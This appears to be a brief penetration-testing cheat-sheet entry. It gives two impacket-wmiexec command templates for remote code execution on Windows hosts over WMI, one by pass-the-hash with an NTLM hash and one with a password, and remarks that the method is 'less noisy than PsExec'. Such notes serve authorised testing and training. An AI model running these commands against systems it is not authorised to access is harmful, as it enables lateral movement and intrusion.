

> [!TLDR]
> **WHEN → CHECK → COMMAND → OUTPUT → NEXT → ALTERNATIVE**

```bash
# WMI execution
impacket-wmiexec <domain>/<user>@<IP> -hashes :<NTLM-hash>
```


```bash
# WMI (less noisy than PsExec)
impacket-wmiexec <domain>/<user>:<pass>@<IP>
```